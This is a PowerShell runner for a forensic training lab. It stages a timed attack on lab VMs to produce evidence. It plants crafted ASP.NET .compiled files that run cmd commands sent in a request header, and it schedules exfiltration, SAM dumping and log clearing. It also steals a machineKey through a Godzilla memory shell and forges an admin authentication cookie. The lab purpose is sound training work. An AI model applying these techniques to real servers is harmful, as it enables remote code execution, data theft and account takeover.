# Second-generation NemesIIs lab live run (WEB01 = elhawamdeya.com, FILE01,
# Kali attacker 45.39.198.18). Runs the fixed lab steps, real Godzilla .NET
# VirtualPathProvider memory-shell interaction, machineKey theft, IT.Hassan
# backup/patch/app-pool recycle, and post-patch forged-cookie re-entry.
# Run from a Windows host PowerShell (not elevated):
#   powershell -ExecutionPolicy Bypass -File G:\Vms\NemesIIs_Lab\Build\Invoke-LabRun2.ps1
#   ... -WhatIf   prints the schedule and changes nothing.
param([string]$Kali, [switch]$WhatIf)
$ErrorActionPreference = 'Stop'

$cfg = Import-PowerShellDataFile (Join-Path $PSScriptRoot 'Lab.config.psd1')
$lab = Split-Path $PSScriptRoot -Parent
$web = $cfg.Machines.WEB01.IP
$file01 = $cfg.Machines.FILE01.IP
$kaliIp = if ($Kali) { $Kali } else { $cfg.KaliIP }
$vmrun = 'H:\VMware\vmrun.exe'
$log = Join-Path $lab 'Logs\run2-log.txt'
$plantDir = Join-Path $PSScriptRoot '.plant2'
$guestK = @('-T', 'ws', '-gu', $cfg.KaliUser, '-gp', $cfg.KaliPassword)
$tail = '/.../.../.../.../.../.../.../.../Windows/WinSxS/amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f/default.aspx'

New-Item (Split-Path $log) -ItemType Directory -Force | Out-Null
function Say($m) {
    $line = "$(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')  $m"
    Write-Host $line
    Add-Content -LiteralPath $log -Value $line
}
function Wait-UntilUtc([datetime]$t) {
    $d = ($t - ([datetime]::UtcNow)).TotalMilliseconds
    if ($d -gt 0) { Start-Sleep -Milliseconds ([int][Math]::Ceiling($d)) }
}
function Invoke-VmRun {
    param([string[]]$VmArgs, [switch]$IgnoreError)
    $prev = $ErrorActionPreference; $ErrorActionPreference = 'Continue'
    $out = @(& $vmrun @VmArgs 2>&1); $code = $LASTEXITCODE
    $ErrorActionPreference = $prev
    if ($code -ne 0 -and -not $IgnoreError) { throw "vmrun $($VmArgs -join ' ') failed (exit $code): $($out -join ' ')" }
    $out
}
function Invoke-Net {
    param([string[]]$NetArgs, [switch]$IgnoreError)
    $prev = $ErrorActionPreference; $ErrorActionPreference = 'Continue'
    $out = @(& net.exe @NetArgs 2>&1 | Out-String); $code = $LASTEXITCODE
    $ErrorActionPreference = $prev
    if ($code -ne 0 -and -not $IgnoreError) { throw "net $($NetArgs -join ' ') failed (exit $code): $out" }
}
function Connect-Share([string]$ip, [string]$pw) {
    Invoke-Net @('use', "\\$ip\C$", '/delete') -IgnoreError | Out-Null
    Invoke-Net @('use', "\\$ip\C$", $pw, '/user:Administrator') | Out-Null
}
function Disconnect-Share([string]$ip) { Invoke-Net @('use', "\\$ip\C$", '/delete') -IgnoreError | Out-Null }
function Invoke-SchTasks {
    param([string]$Ip, [string]$Pw, [string[]]$TaskArgs, [switch]$IgnoreError)
    $prev = $ErrorActionPreference; $ErrorActionPreference = 'Continue'
    $out = @(& schtasks.exe /s $Ip /u Administrator /p $Pw @TaskArgs 2>&1 | Out-String); $code = $LASTEXITCODE
    $ErrorActionPreference = $prev
    if ($code -ne 0 -and -not $IgnoreError) { throw "schtasks $($TaskArgs -join ' ') on $Ip failed ($code): $out" }
    $out
}
function Wait-RemoteText([string]$Path, [string]$Needle, [int]$TimeoutSec = 90) {
    $deadline = (Get-Date).AddSeconds($TimeoutSec)
    $t = ''
    do {
        if (Test-Path -LiteralPath $Path) {
            $t = Get-Content -LiteralPath $Path -Raw -ErrorAction SilentlyContinue
            if ($t -match $Needle) { return $t }
        }
        Start-Sleep -Seconds 1
    } while ((Get-Date) -lt $deadline)
    throw "Timed out waiting for '$Needle' in $Path. Last content: $t"
}

function Offset([string]$Text) {
    $p = $Text -split ':'
    if ($p.Count -eq 2) { [timespan]::FromMinutes([int]$p[0]).Add([timespan]::FromSeconds([int]$p[1])) }
    else { [timespan]$Text }
}

# Fixed requests against the lab page on elhawamdeya.com. who=attacker .18.
$schedule = @(
    [pscustomobject]@{ ID = 'aaaa0001'; At = '00:00'; Step = 1;  Memo = 'whoami' }
    [pscustomobject]@{ ID = 'aaaa0002'; At = '00:03'; Step = 2;  Memo = 'read whoami' }
    [pscustomobject]@{ ID = 'aaaa0003'; At = '00:10'; Step = 3;  Memo = 'curl payload' }
    [pscustomobject]@{ ID = 'aaaa0004'; At = '00:15'; Step = 4;  Memo = 'net localgroup Administrators' }
    [pscustomobject]@{ ID = 'aaaa0005'; At = '00:25'; Step = 5;  Memo = 'net use FILE01 Administrator' }
    [pscustomobject]@{ ID = 'aaaa0006'; At = '00:40'; Step = 6;  Memo = 'robocopy Finance' }
    [pscustomobject]@{ ID = 'aaaa0007'; At = '00:55'; Step = 7;  Memo = 'curl -T Finance.zip' }
    [pscustomobject]@{ ID = 'aaaa0008'; At = '01:05'; Step = 8;  Memo = 'certutil urlcache' }
    [pscustomobject]@{ ID = 'aaaa0010'; At = '02:00'; Step = 14; Memo = 'net user svc_help' }
    [pscustomobject]@{ ID = 'aaaa0011'; At = '02:10'; Step = 15; Memo = 'reg save SAM' }
    [pscustomobject]@{ ID = 'aaaa0012'; At = '02:20'; Step = 16; Memo = 'bitsadmin job1' }
    [pscustomobject]@{ ID = 'aaaa0013'; At = '02:30'; Step = 17; Memo = 'updates.aspx' }
    [pscustomobject]@{ ID = 'aaaa0015'; At = '02:35'; Step = 19; Memo = 'real memory shell' }
    [pscustomobject]@{ ID = 'aaaa0014'; At = '02:45'; Step = 18; Memo = 'netsh advfirewall' }
    [pscustomobject]@{ ID = 'aaaa0009'; At = '03:10'; Step = 9;  Memo = 'cleanup and log clear' }
)

if ($WhatIf) {
    "T0 = next whole UTC minute + 5 seconds (min 25 s from now)"
    foreach ($r in $schedule) { "  $($r.ID)  $($r.At)  step $($r.Step)  $($r.Memo)" }
    "  02:40  Godzilla official client: whoami + download web.config (machineKey theft)"
    "  02:55  host copies stolen web.config from Kali, mints forged .ASPXAUTH_ELH cookie, copies to Kali"
    "  03:20  live VMware snapshot memory capture of WEB01 (memory.vmem + memory.vmsn)"
    "  14:00  IT.Hassan: backup site, remove Lab.aspx/updates.aspx, reset admin password, recycle app pool (machineKey unchanged)"
    "  14:40  Godzilla after-patch check (expected init=false)"
    "  15:30  Kali sends forged .ASPXAUTH_ELH to /admin/Default.aspx (expected HTTP 200)"
    "Would prep WEB01/FILE01/Kali, plant $($schedule.Count) .compiled pages, run the schedule and collect Kali evidence."
    return
}

# ---------- 0. VMs running and prep ----------
Say 'Run2 starting'
$vmList = @(& $vmrun -T ws list 2>$null | Where-Object { $_ -match '\.vmx$' })
foreach ($need in @((Join-Path $cfg.VmRoot 'WEB01\WEB01.vmx'), (Join-Path $cfg.VmRoot 'FILE01\FILE01.vmx'), $cfg.KaliVmx)) {
    $norm = ($need -replace '/', '\').ToLowerInvariant()
    if (-not @($vmList | Where-Object { (($_ -replace '/', '\').Trim().ToLowerInvariant()) -eq $norm }).Count) { throw "VM not running: $need" }
}
foreach ($ip in $web, $file01, $kaliIp) {
    if (-not (Test-Connection -ComputerName $ip -Count 1 -Quiet -ErrorAction SilentlyContinue)) { throw "Address $ip does not answer ping" }
}

#copy helpers and run prep tasks
Connect-Share $web $cfg.AdminPassword
Copy-Item -LiteralPath (Join-Path $PSScriptRoot 'Prep-WEB01.ps1') -Destination "\\$web\C$\Lab\Prep-WEB01.ps1" -Force
Copy-Item -LiteralPath (Join-Path $PSScriptRoot 'Site\Patch-Site.ps1') -Destination "\\$web\C$\Lab\Patch-Site.ps1" -Force
Remove-Item -LiteralPath ("\\$web\C$\Lab\it-hassan-patch.txt") -Force -ErrorAction SilentlyContinue
[IO.File]::WriteAllText("\\$web\C$\Lab\prep.log", "")
Disconnect-Share $web
Invoke-SchTasks $web $cfg.AdminPassword @('/delete','/tn','PrepWeb01','/f') -IgnoreError | Out-Null
Invoke-SchTasks $web $cfg.AdminPassword @('/create','/tn','PrepWeb01','/tr','powershell -NoProfile -ExecutionPolicy Bypass -File C:\Lab\Prep-WEB01.ps1','/sc','once','/st','00:00','/rl','highest','/f') | Out-Null
Invoke-SchTasks $web $cfg.AdminPassword @('/run','/tn','PrepWeb01') | Out-Null

Connect-Share $file01 $cfg.AdminPassword
Copy-Item -LiteralPath (Join-Path $PSScriptRoot 'Prep-FILE01.ps1') -Destination "\\$file01\C$\Lab\Prep-FILE01.ps1" -Force
[IO.File]::WriteAllText("\\$file01\C$\Lab\prep.log", "")
Disconnect-Share $file01
Invoke-SchTasks $file01 $cfg.AdminPassword @('/delete','/tn','PrepFile01','/f') -IgnoreError | Out-Null
Invoke-SchTasks $file01 $cfg.AdminPassword @('/create','/tn','PrepFile01','/tr','powershell -NoProfile -ExecutionPolicy Bypass -File C:\Lab\Prep-FILE01.ps1','/sc','once','/st','00:00','/rl','highest','/f') | Out-Null
Invoke-SchTasks $file01 $cfg.AdminPassword @('/run','/tn','PrepFile01') | Out-Null

Say 'Waiting for WEB01 and FILE01 prep'
Connect-Share $web $cfg.AdminPassword
$t = Wait-RemoteText "\\$web\C$\Lab\prep.log" 'DONE' 90
Say 'WEB01 prep: ' + (($t -split "`r?`n" | Select-Object -Last 4) -join ' | ')
# discover new site's compiled directory
$compiledRoot = "\\$web\C$\Windows\Microsoft.NET\Framework64\v4.0.30319\Temporary ASP.NET Files\root"
$labCompiled = Get-ChildItem -LiteralPath $compiledRoot -Recurse -Filter 'lab.aspx.cdcab7d2.compiled' -ErrorAction SilentlyContinue | Sort-Object LastWriteTimeUtc -Descending | Select-Object -First 1
if (-not $labCompiled) { throw "Could not find new-site lab.aspx.cdcab7d2.compiled under $compiledRoot" }
$destDir = $labCompiled.Directory.FullName
Say "Compiled dir: $destDir"
Disconnect-Share $web

Connect-Share $file01 $cfg.AdminPassword
$t2 = Wait-RemoteText "\\$file01\C$\Lab\prep.log" 'DONE' 60
Say 'FILE01 prep: ' + (($t2 -split "`r?`n" | Select-Object -Last 3) -join ' | ')
Disconnect-Share $file01

# Kali cleanup / files
Invoke-VmRun ($guestK + @('runProgramInGuest', $cfg.KaliVmx, '/usr/bin/pkill', '-f', '/home/kali/lab/serve.py')) -IgnoreError | Out-Null
Invoke-VmRun ($guestK + @('runProgramInGuest', $cfg.KaliVmx, '/usr/bin/pkill', '-f', '/home/kali/lab/kali-run2.sh')) -IgnoreError | Out-Null
Invoke-VmRun ($guestK + @('runProgramInGuest', $cfg.KaliVmx, '/bin/rm', '-rf', '/home/kali/lab')) -IgnoreError | Out-Null
foreach ($d in '/home/kali/lab', '/home/kali/lab/payloads', '/home/kali/lab/loot') {
    Invoke-VmRun ($guestK + @('createDirectoryInGuest', $cfg.KaliVmx, $d)) -IgnoreError | Out-Null
}
$payload = Join-Path $PSScriptRoot 'Kali\payloads\payload.bin'
New-Item (Split-Path $payload) -ItemType Directory -Force | Out-Null
if (-not (Test-Path -LiteralPath $payload)) { [IO.File]::WriteAllText($payload, "NemesIIS lab payload - harmless text`n") }
Invoke-VmRun ($guestK + @('copyFileFromHostToGuest', $cfg.KaliVmx, $payload, '/home/kali/lab/payloads/payload.bin')) | Out-Null
Invoke-VmRun ($guestK + @('copyFileFromHostToGuest', $cfg.KaliVmx, (Join-Path $PSScriptRoot 'Kali\serve.py'), '/home/kali/lab/serve.py')) | Out-Null
Invoke-VmRun ($guestK + @('copyFileFromHostToGuest', $cfg.KaliVmx, (Join-Path $PSScriptRoot 'Godzilla\godzilla-client.js'), '/home/kali/lab/godzilla-client.js')) | Out-Null
# Start payload server, wait for HTTP
Invoke-VmRun ($guestK + @('runProgramInGuest', $cfg.KaliVmx, '-noWait', '/usr/bin/python3', '/home/kali/lab/serve.py')) | Out-Null
$served = $false
$deadline = (Get-Date).AddSeconds(30)
do {
    $prev = $ErrorActionPreference; $ErrorActionPreference = 'Continue'
    $null = & $vmrun @($guestK + @('runProgramInGuest', $cfg.KaliVmx, '/usr/bin/curl', '-fsS', '-m', '3', '-o', '/dev/null', 'http://127.0.0.1:8000/payload.bin')) 2>&1
    $code = $LASTEXITCODE
    $ErrorActionPreference = $prev
    if ($code -eq 0) { $served = $true; break }
    Start-Sleep -Seconds 1
} while ((Get-Date) -lt $deadline)
if (-not $served) { throw "Kali payload server did not answer on http://${kaliIp}:8000/payload.bin" }
Say 'Kali server answers on port 8000'

# ---------- 1. T0 and generation ----------
$now = [datetime]::SpecifyKind([datetime]::UtcNow, 'Utc')
$t0 = [datetime]::SpecifyKind($now.AddMinutes(1).AddSeconds(-$now.Second).AddMilliseconds(-$now.Millisecond).AddSeconds(5), 'Utc')
if (($t0 - $now).TotalSeconds -lt 25) { $t0 = $t0.AddMinutes(1) }
Say "T0 = $($t0.ToString('yyyy-MM-dd HH:mm:ss')) UTC"
function Stamps($row) { [datetime]::SpecifyKind($t0.Add((Offset $row.At)), 'Utc') }
$gzAt = [datetime]::SpecifyKind($t0.Add((Offset '02:40')), 'Utc')
$forgeAt = [datetime]::SpecifyKind($t0.Add((Offset '02:55')), 'Utc')
$captureAt = [datetime]::SpecifyKind($t0.Add((Offset '03:20')), 'Utc')
$patchAt = [datetime]::SpecifyKind($t0.Add((Offset '14:00')), 'Utc')
$checkAt = [datetime]::SpecifyKind($t0.Add((Offset '14:40')), 'Utc')
$reentryAt = [datetime]::SpecifyKind($t0.Add((Offset '15:30')), 'Utc')
$endAt = [datetime]::SpecifyKind($t0.Add((Offset '15:50')), 'Utc')

# Planted .compiled pages, same lab pattern as the first-generation runner.
$ls = [string][char]0x2028; $lq = [string][char]0x201c; $rq = [string][char]0x201d
$readRows = @{ aaaa0002 = 'oaaaa1.txt' }
function PageCode($id) {
    if ($readRows.ContainsKey($id)) {
        "Dim r=HttpContext.Current.Response${ls}On Error Resume Next${ls}r.BinaryWrite(System.IO.File.ReadAllBytes(System.IO.Path.GetTempPath()&${lq}$($readRows[$id])${rq}))${ls}r.End"
    } else {
        "Dim r=HttpContext.Current.Response${ls}System.Diagnostics.Process.Start(${lq}cmd${rq},HttpContext.Current.Request.Headers(${lq}X-C${rq}))${ls}r.Write(${lq}OK${rq})${ls}r.End"
    }
}
if (Test-Path -LiteralPath $plantDir) { Remove-Item -LiteralPath $plantDir -Recurse -Force }
New-Item -ItemType Directory -Force -Path $plantDir | Out-Null
$items = @(); $n = 0
foreach ($r in $schedule) {
    $n++
    $code = PageCode $r.ID
    $vp = [Security.SecurityElement]::Escape("/x${ls}Shared Sub New${ls}$code${ls}End Sub${ls}'$($r.ID)$tail")
    $src = Join-Path $plantDir ("labplant.{0:x8}.compiled" -f $n)
    [IO.File]::WriteAllText($src, "<?xml version=`"1.0`" encoding=`"utf-8`"?>`r`n<preserve resultType=`"3`" virtualPath=`"$vp`" hash=`"1`" assembly=`"App_Web_x`" />")
    $items += [pscustomobject]@{ ID = $r.ID; No = $n; Src = $src; At = (Stamps $r) }
}
# Render Kali timeline in UTC order: lab hits, Godzilla at its offset, check after patch, cookie reentry.
$timeline = @()
foreach ($r in $schedule) {
    $at = Stamps $r
    $url = "http://elhawamdeya.com/Lab.aspx?step=$($r.Step)&id='$($r.ID)$tail"
    $timeline += [pscustomobject]@{ At = $at; Line = "hit '$($at.ToString('yyyy-MM-dd HH:mm:ss'))' '$kaliIp' `"$url`"" }
}
$timeline += [pscustomobject]@{ At = $gzAt; Line = "godzilla_run '$($gzAt.ToString('yyyy-MM-dd HH:mm:ss'))' '/home/kali/lab/loot/godzilla'" }
$timeline += [pscustomobject]@{ At = $checkAt; Line = "godzilla_run '$($checkAt.ToString('yyyy-MM-dd HH:mm:ss'))' '/home/kali/lab/loot/godzilla-after-patch'" }
$timeline += [pscustomobject]@{ At = $reentryAt; Line = "reentry '$($reentryAt.ToString('yyyy-MM-dd HH:mm:ss'))'" }
$lines = @($timeline | Sort-Object At | ForEach-Object { $_.Line })
$template = [IO.File]::ReadAllText((Join-Path $PSScriptRoot 'Kali\kali-run2.sh.in'))
$script = $template.Replace('{{LINES}}', ($lines -join "`n"))
$scriptPath = Join-Path $PSScriptRoot 'Kali\kali-run2.sh'
[IO.File]::WriteAllText($scriptPath, $script.Replace("`r`n", "`n"))
Invoke-VmRun ($guestK + @('copyFileFromHostToGuest', $cfg.KaliVmx, $scriptPath, '/home/kali/lab/kali-run2.sh')) | Out-Null
Say "Copied kali-run2.sh with $($schedule.Count) steps, Godzilla at $($gzAt.ToString('HH:mm:ss')), capture at $($captureAt.ToString('HH:mm:ss')), patch at $($patchAt.ToString('HH:mm:ss')), reentry at $($reentryAt.ToString('HH:mm:ss'))"

# Clean any previous planted pages in dest and copy-free planting job.
Connect-Share $web $cfg.AdminPassword
Get-ChildItem -LiteralPath $destDir -Filter 'labplant.*.compiled' -ErrorAction SilentlyContinue | Remove-Item -Force -ErrorAction SilentlyContinue
Disconnect-Share $web
$plantLog = Join-Path $lab 'Logs\run2-plant.log'
Remove-Item -LiteralPath $plantLog -Force -ErrorAction SilentlyContinue
$plant = Start-Job -ScriptBlock {
    param($rows, $to, $web, $pw, $plantLog)
    $prev = $ErrorActionPreference; $ErrorActionPreference = 'Continue'
    $null = & net.exe use "\\$web\C$" $pw '/user:Administrator' 2>&1
    $ErrorActionPreference = 'Stop'
    foreach ($i in $rows) {
        $wait = ($i.At - [datetime]::UtcNow).TotalSeconds - 1
        if ($wait -gt 0) { Start-Sleep -Seconds ([int][Math]::Ceiling($wait)) }
        $name = Split-Path $i.Src -Leaf
        $path = Join-Path $to $name
        Copy-Item -LiteralPath $i.Src -Destination $path -Force
        [IO.File]::SetLastWriteTimeUtc($path, $i.At)
        Add-Content -LiteralPath $plantLog -Value "planted $($i.ID) $($i.At.ToString('o'))"
    }
} -ArgumentList $items, $destDir, $web, $cfg.AdminPassword, $plantLog
Start-Sleep -Seconds 2
if ($plant.State -ne 'Running') { throw "Planted-page job did not start: $($plant.State)" }

# Start Kali master script without waiting; it handles Lab hits, Godzilla runs and reentry.
Invoke-VmRun ($guestK + @('runProgramInGuest', $cfg.KaliVmx, '-noWait', '/bin/bash', '/home/kali/lab/kali-run2.sh')) | Out-Null
Say 'Kali run2 script started (noWait)'

# ---------- 2. At +02:55 steal web.config from Kali and forge cookie ----------
Wait-UntilUtc $forgeAt
$stolenLocal = Join-Path $lab '.tmp\stolen-web.config'
Remove-Item -LiteralPath $stolenLocal -Force -ErrorAction SilentlyContinue
$ok = $false
for ($i = 0; $i -lt 25; $i++) {
    Invoke-VmRun ($guestK + @('copyFileFromGuestToHost', $cfg.KaliVmx, '/home/kali/lab/loot/godzilla-web.config', $stolenLocal)) -IgnoreError | Out-Null
    if ((Test-Path -LiteralPath $stolenLocal) -and ((Get-Item -LiteralPath $stolenLocal).Length -gt 800)) { $ok = $true; break }
    Start-Sleep -Seconds 2
}
if (-not $ok) { throw 'Stolen web.config did not arrive in Kali loot by +02:55' }
Say "Stolen web.config received: $((Get-Item -LiteralPath $stolenLocal).Length) bytes"
$wcText = [IO.File]::ReadAllText($stolenLocal)
if ($wcText -notmatch '<machineKey') { throw 'Stolen web.config does not contain machineKey' }
$cfgPort = $wcText -replace '<machineKey ', '<machineKey compatibilityMode="Framework45" '
if ($cfgPort -notmatch 'compatibilityMode="Framework45"') { throw 'Could not add Framework45 compatibilityMode to forge config' }
$forgeConfig = Join-Path $PSScriptRoot 'CookieForge\ForgeCookie.exe.config'
[IO.File]::WriteAllText($forgeConfig, $cfgPort, (New-Object System.Text.UTF8Encoding($false)))
$forgeExe = Join-Path $PSScriptRoot 'CookieForge\ForgeCookie.exe'
$prevEap = $ErrorActionPreference; $ErrorActionPreference = 'Continue'
$cookie = (& $forgeExe admin 2>&1 | Out-String).Trim()
$ErrorActionPreference = $prevEap
if ($LASTEXITCODE -ne 0 -or $cookie -notmatch '^[0-9A-Fa-f]{100,}$') { throw "ForgeCookie failed: exit=$LASTEXITCODE output=$cookie" }
$cookie = $cookie.Trim()
[IO.File]::WriteAllText((Join-Path $PSScriptRoot 'CookieForge\cookie.txt'), $cookie, (New-Object System.Text.UTF8Encoding($false)))
$cookieKali = Join-Path $lab '.tmp\forged-cookie.txt'
[IO.File]::WriteAllText($cookieKali, $cookie, (New-Object System.Text.UTF8Encoding($false)))
Invoke-VmRun ($guestK + @('copyFileFromHostToGuest', $cfg.KaliVmx, $cookieKali, '/home/kali/lab/loot/forged-cookie.txt')) | Out-Null
Say "Forged .ASPXAUTH_ELH cookie ($($cookie.Length) hex chars) copied to Kali"

# ---------- 3. Check planting job after last hit ----------
Wait-UntilUtc ($t0.Add((Offset '03:20')))
$pj = Wait-Job -Job $plant -Timeout 15
if (-not $pj) { throw 'Planting job still running at +03:20' }
if ($plant.State -ne 'Completed') {
    Receive-Job -Job $plant -ErrorAction SilentlyContinue | ForEach-Object { Say "plant: $_" }
    throw "Planting job ended as $($plant.State)"
}
Receive-Job -Job $plant -ErrorAction SilentlyContinue | Out-Null
Remove-Job -Job $plant -Force -ErrorAction SilentlyContinue
Say "Planting job completed: $((Get-Content -LiteralPath $plantLog -ErrorAction SilentlyContinue | Measure-Object).Count) pages"

# ---------- 3b. Live memory snapshot at +03:20 ----------
Wait-UntilUtc $captureAt
Say 'Starting live memory snapshot capture of WEB01'
& (Join-Path $PSScriptRoot 'Capture-Memory.ps1')
if (-not (Test-Path -LiteralPath (Join-Path $lab 'Evidence\WEB01\memory.vmem')) -or -not (Test-Path -LiteralPath (Join-Path $lab 'Evidence\WEB01\memory.vmsn'))) { throw 'Memory snapshot files missing in Evidence\WEB01' }
Say 'Memory snapshot capture complete'

# ---------- 4. IT.Hassan patch at +07:30 ----------
Wait-UntilUtc $patchAt
Connect-Share $web $cfg.AdminPassword
Remove-Item -LiteralPath "\\$web\C$\Lab\it-hassan-patch.txt" -Force -ErrorAction SilentlyContinue
Copy-Item -LiteralPath (Join-Path $PSScriptRoot 'Site\Patch-Site.ps1') -Destination "\\$web\C$\Lab\Patch-Site.ps1" -Force
Disconnect-Share $web
Invoke-SchTasks $web $cfg.AdminPassword @('/delete','/tn','ITPatch','/f') -IgnoreError | Out-Null
Invoke-SchTasks $web $cfg.AdminPassword @('/create','/tn','ITPatch','/tr','powershell -NoProfile -ExecutionPolicy Bypass -File C:\Lab\Patch-Site.ps1','/sc','once','/st','00:00','/rl','highest','/f') | Out-Null
Invoke-SchTasks $web $cfg.AdminPassword @('/run','/tn','ITPatch') | Out-Null
Connect-Share $web $cfg.AdminPassword
$patchLog = Wait-RemoteText "\\$web\C$\Lab\it-hassan-patch.txt" 'DONE|ERROR' 90
Disconnect-Share $web
foreach ($line in ($patchLog -split "`r?`n")) { if ($line.Trim()) { Say "IT.Hassan: $line" } }
if ($patchLog -notmatch 'DONE') { throw 'IT.Hassan patch script reported ERROR' }

# ---------- 5. Wait for reentry + collection ----------
Wait-UntilUtc $endAt
$evKali = Join-Path $lab 'Evidence\Kali'
New-Item -ItemType Directory -Force -Path $evKali | Out-Null
Invoke-VmRun ($guestK + @('runProgramInGuest', $cfg.KaliVmx, '/bin/tar', '-czf', '/home/kali/lab/kali-evidence.tgz', '-C', '/home/kali/lab', 'loot', 'godzilla-client.js', 'serve.py', 'serve.log')) -IgnoreError | Out-Null
Invoke-VmRun ($guestK + @('copyFileFromGuestToHost', $cfg.KaliVmx, '/home/kali/lab/kali-evidence.tgz', (Join-Path $evKali 'kali-evidence.tgz'))) | Out-Null
Invoke-VmRun ($guestK + @('copyFileFromGuestToHost', $cfg.KaliVmx, '/home/kali/lab/loot/kali-log.txt', (Join-Path $evKali 'kali-log.txt'))) -IgnoreError | Out-Null
Invoke-VmRun ($guestK + @('copyFileFromGuestToHost', $cfg.KaliVmx, '/home/kali/lab/loot/godzilla-result.txt', (Join-Path $evKali 'godzilla-result.txt'))) -IgnoreError | Out-Null
Invoke-VmRun ($guestK + @('copyFileFromGuestToHost', $cfg.KaliVmx, '/home/kali/lab/loot/godzilla-after-patch-result.txt', (Join-Path $evKali 'godzilla-after-patch-result.txt'))) -IgnoreError | Out-Null
Invoke-VmRun ($guestK + @('copyFileFromGuestToHost', $cfg.KaliVmx, '/home/kali/lab/loot/reentry-body.txt', (Join-Path $evKali 'reentry-body.txt'))) -IgnoreError | Out-Null
Invoke-VmRun ($guestK + @('copyFileFromGuestToHost', $cfg.KaliVmx, '/home/kali/lab/loot/reentry-headers.txt', (Join-Path $evKali 'reentry-headers.txt'))) -IgnoreError | Out-Null
Invoke-VmRun ($guestK + @('runProgramInGuest', $cfg.KaliVmx, '/usr/bin/pkill', '-f', '/home/kali/lab/serve.py')) -IgnoreError | Out-Null
if (Test-Path (Join-Path $evKali 'kali-log.txt')) {
    Say '--- Kali log tail ---'
    Get-Content -LiteralPath (Join-Path $evKali 'kali-log.txt') -Tail 12 | ForEach-Object { Say $_ }
}
Say 'Run2 finished'
